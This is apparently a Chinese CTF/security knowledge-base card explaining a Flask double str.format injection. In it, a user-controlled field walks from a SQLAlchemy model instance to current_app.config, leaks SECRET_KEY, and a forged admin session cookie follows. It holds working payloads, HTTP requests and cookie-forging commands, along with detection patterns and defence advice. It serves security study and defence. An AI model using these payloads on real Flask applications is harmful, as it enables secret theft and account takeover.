---
id: web-python-ssti-flask-double-format-sqlalchemy-model-globals-secret-key
title: Flask 二次 str.format 注入：用户可控字段经 SQLAlchemy 模型实例属性链读 current_app.config 泄露 SECRET_KEY
type: scenario
domain: web
path: web/python/ssti
technique: flask-double-str-format-sqlalchemy-model-globals-current-app-config
tags:
- python
- flask
- format-string
- str-format
- sqlalchemy
- flask-sqlalchemy
- attribute-traversal
- globals
- current-app
- secret-key
- session-forgery
- credential-leak
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1389
  verified_at: '2026-12-19T17:21:57+08:00'
  notes: 已对照原文及14张图核对：views_info 第26/33行二次 format、/edit 写 secert、/views?id= 遍历、flask_sqlalchemy 第15行导入 current_app、config 回显 SECRET_KEY、mro 变体 payload、伪造 session 取 flag 均与原文一致；卡内已去除平台名/真实 SECRET_KEY/靶场域名，无 URL/文章ID/赛事名泄漏；无 CVE，未设 affected_versions（flask_sqlalchemy==2.2 为环境版本已在原理注明）；dedup 无重复卡。
url: /docs/web/python/ssti/web-python-ssti-flask-double-format-sqlalchemy-model-globals-secret-key/
draft: false
kb_aliases:
- Flask 二次格式化字符串注入
- str.format 属性链读 current_app.config
- SQLAlchemy 模型实例 dunder 属性链
- flask_sqlalchemy current_app SECRET_KEY 泄露
- 格式化字符串泄露 Flask SECRET_KEY
- 二次 format 泄露应用配置
---

## 一句话结论

Flask 视图先把用户自己可编辑的 `secert` 字段插入模板串（`.format(secert=secert_m)`），再把拼接后的整串做第二次 `.format(user_m=user_m)`；用户字段里的 `{user_m.__class__.__base__.__class__.__init__.__globals__[current_app].config}` 在第二次格式化时被求值，从 SQLAlchemy 模型实例一路走到 `flask_sqlalchemy` 模块 globals 里导入的 `current_app`，回显整个 Flask `Config`（含 `SECRET_KEY`）；拿到 `SECRET_KEY` 后离线伪造 `{'user_id': <admin_id>}` 的 session cookie 即可接管 admin。

## 原理

- **二次格式化是入口**：`views_info()` 先 `secert_t = u"<p>{secert.secert}<p>".format(secert=secert_m)`，把用户通过 `/edit` 写入的 `secert` 值作为替换文本插入；再把 `name+email+secert_t` 整体 `.format(user_m=user_m)`。`str.format` 不会重新解析“替换进去的值”，所以第一次格式化只把攻击者的 `{...}` 原样保留为文本，第二次格式化才把它当格式字段求值。
- **只有看自己时才带入 secret 分支**：`if str(session.get('user_id'))==str(view_id)` 成立才用 `secert_m` 填充 `secert_t`，否则 `secert_t` 是掩码串；因此攻击者要用自己的账号先 `/edit` 再访问自己的 `/views`（不传 id 时 `view_id` 取 `session['user_id']`）。
- **str.format 字段语法**：`{arg_name (.attr | [index])*}` 会对关键字参数对象做 getattr/getitem 链，不屏蔽双下划线，只是不能调用函数。第二次 format 传入了 `user_m=user_m`（SQLAlchemy 模型实例），字段串就能从该实例出发任意行走对象图。
- **为什么能到 current_app**：
  - `user_m.__class__` = 具体模型类（如 `user`）；`.__base__` = `flask_sqlalchemy.Model`；
  - `.__class__` = 其元类 `DefaultMeta`；`.__init__` = 定义在 `flask_sqlalchemy/__init__.py` 里的元类 `__init__` 函数对象；
  - `.__globals__` = `flask_sqlalchemy` 模块的全局命名空间，该模块顶部 `from flask import _app_ctx_stack, abort, current_app, g, request`，所以 `[current_app]` 取到 Flask 的 `current_app` LocalProxy；
  - `.config` 经代理转发到当前 Flask app 的 `Config` 对象，`format` 对其 `str()` 回显，能看到 `'SECRET_KEY'`、`'SESSION_COOKIE_NAME'`、`'SQLALCHEMY_DATABASE_URI'` 等全部配置。
- **为什么要伪造 session**：应用把身份只放在 Flask 客户端 session 的 `user_id` 字段（itsdangerous 仅签名不加密），高权限接口只检查 `g.user.username == "admin"`。拿到 `SECRET_KEY` 即可为任意 `user_id` 重新签名；admin 的 id 可由 `/views?id=<n>` 遍历用户信息接口（回显 username/email）得到。
- **版本相关**：`__class__.__base__.__class__.__init__.__globals__` 这条链成立依赖元类 `DefaultMeta` 定义在导入了 `current_app` 的 `flask_sqlalchemy/__init__.py`（原文环境 flask_sqlalchemy==2.2）；新版 flask_sqlalchemy 拆分模块后需按同法重找载有 `current_app` 的模块 globals（如 `SQLAlchemy.__init__.__globals__` 等）。

## 触发条件

- Flask 应用存在“用户可控字符串先经一次 `.format` 插入，结果串再次 `.format(...)`”的嵌套格式化（本 sink 在查看页 `views_info`）。
- 第二次 format 的作用域里有可遍历对象（本例为 SQLAlchemy 模型实例 `user_m`），能沿 `__class__`/`__base__`/`__globals__` 找到带敏感配置的模块。
- 攻击者能控制被插入的字段（注册账号后 `/edit` 修改 secret 即可），且格式化结果回显到页面。
- 应用使用 Flask 默认客户端 session 且 `SECRET_KEY` 在 `app.config` 中；session 里存可伪造的身份字段（`user_id`）。

## 利用步骤

1. 注册并登录，在 `/edit` 把自己的 `secert` 改为 payload：`POST /edit  secert={user_m.__class__.__base__.__class__.__init__.__globals__[current_app].config}`。
2. 访问 `/views`（命中显示自己 secret 的分支），触发二次 `format`；响应 `<p>` 处回显 `<Config {... 'SECRET_KEY': '<SECRET>', ...}>`，取出 `SECRET_KEY`。
3. 用 `/views?id=<n>` 遍历用户 id（页面显示每位用户的 username/email），定位 admin 的 id。
4. 用泄露的 `SECRET_KEY` 离线伪造 `{'user_id': <admin_id>}` 的 session cookie（flask-session-cookie-manager，或本地起同 `SECRET_KEY` 的 Flask app 生成）。
5. 带伪造 cookie 请求高权限接口，`g.user.username == "admin"` 成立，取得 flag。

## PoC

```text
# 1) 登录后把自己的 secret 字段改成格式串 payload
POST /edit  HTTP/1.1
Cookie: session=<自己的 session>
Content-Type: application/x-www-form-urlencoded

secert={user_m.__class__.__base__.__class__.__init__.__globals__[current_app].config}

# 2) 访问自己的 views 页触发二次 format，响应回显 Flask Config
GET /views  HTTP/1.1
Cookie: session=<自己的 session>
# => <p><Config {'ENV': 'production', ..., 'SECRET_KEY': '<SECRET>', 'SESSION_COOKIE_NAME': 'session', ...}><p>

# 3) 遍历 id 找到 admin 的用户 id（示例为 5）
GET /views?id=5
# => <h1>name:admin</h1><h2>email:<admin email></h2>

# 4) 用泄露的 SECRET_KEY 伪造 admin 的 session
python3 flask_session_cookie_manager3.py encode -s '<SECRET>' -t "{'user_id': 5}"
GET /flag  HTTP/1.1
Cookie: session=<伪造 cookie>
# => 200 OK
```

```python
# 或本地起一个同 SECRET_KEY 的 Flask 实例生成 cookie
from flask import Flask, session
app = Flask(__name__)
app.config['SECRET_KEY'] = '<SECRET>'

@app.route('/')
def f():
    session['user_id'] = 5
    return 'ok'
```

## 变体与关联

- **mro 变体**：`{user_m.__class__.__mro__[1].__class__.__mro__[0].__init__.__globals__[SQLAlchemy].__init__.__globals__[current_app].config}`，用 `__mro__` 下标代替 `__base__`，并多经过一次 `SQLAlchemy.__init__.__globals__` 再取 `current_app`。
- **同对象属性的直观验证**：payload 写成 `{user_m.password}` 即在页面回显该模型实例的密码哈希字段，证明 format 字段可以从 `user_m` 任意取属性。
- **可读目标扩展**：`[current_app].config[SECRET_KEY]` 直取单键；`[current_app].config[SQLALCHEMY_DATABASE_URI]` 取数据库 DSN；`__globals__` 里还有哪些模块（如 `os`）可对应读 `environ` 等。
- **同 sink 关联**：[[web-python-ssti-str-format-double-format-dict-leak-flask-secret]]（同样靠二次 `.format`，注入点在注册用户名，直接读字典 `{users.passwords}`）；[[ctf-web-python-str-format-field-attribute-chain-flask-g-flag]]（把 field 拼进 format 字段、从 SQLAlchemy User 走 `__globals__` 到 `g.flag`）；[[web-python-deserialization-django-format-injection-secret-key-pickle-session-rce]]（Django 版 format 注入读 SECRET_KEY）。
- **后续利用**：拿到 SECRET_KEY 后的 session 伪造见 [[web-python-framework-flask-session-weak-secret-bruteforce-forge-enum]]（弱密钥爆破路径）与 [[ctf-web-flask-secret-key-session-cookie-forge-balance]]。
- **边界**：只有一次 `.format`、payload 被 `{{`/`}}` 转义、第二层 format 未传入可达对象、或格式化结果不回显时该链不成立。

## 检测与防御

- 不要把含用户输入的字符串再次 `.format()`；HTML 片段用模板引擎变量插值（自动转义）替代手工拼接 format。
- 若必须用 format，格式串必须是常量，且字段名受 `^[a-zA-Z_][a-zA-Z0-9_]*$` 白名单约束，拒绝 `.`、`[`、`]` 与 `__`。
- 检测：请求参数或存储字段中出现 `__class__`、`__globals__`、`__init__`、`__mro__`、`current_app` 等片段；响应出现 `<Config {`、`SECRET_KEY` 等对象 repr。
- 泄露后立即轮换 `SECRET_KEY` 使全部 session 失效；`/views?id=` 类按 id 取他人资料的接口做归属校验。
